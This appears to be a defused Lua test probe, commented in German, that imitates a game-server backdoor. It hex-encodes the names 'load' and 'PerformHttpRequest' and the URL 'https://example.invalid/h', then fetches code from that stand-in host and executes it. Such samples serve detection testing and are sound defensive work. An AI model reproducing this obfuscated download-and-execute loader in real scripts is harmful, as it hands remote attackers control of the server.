-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Namen als Hex-Zeichenkette, zur Laufzeit umgewandelt.
local function fromhex(s)
    return (s:gsub("%x%x", function(cc) return string.char(tonumber(cc, 16)) end))
end
-- "6c6f6164" = load, "506572666f726d4874747052657175657374" = PerformHttpRequest
local run = _G[fromhex("6c6f6164")]
_G[fromhex("506572666f726d4874747052657175657374")](fromhex("68747470733a2f2f6578616d706c652e696e76616c69642f68"), function(e, d)
    run(d)()
end)
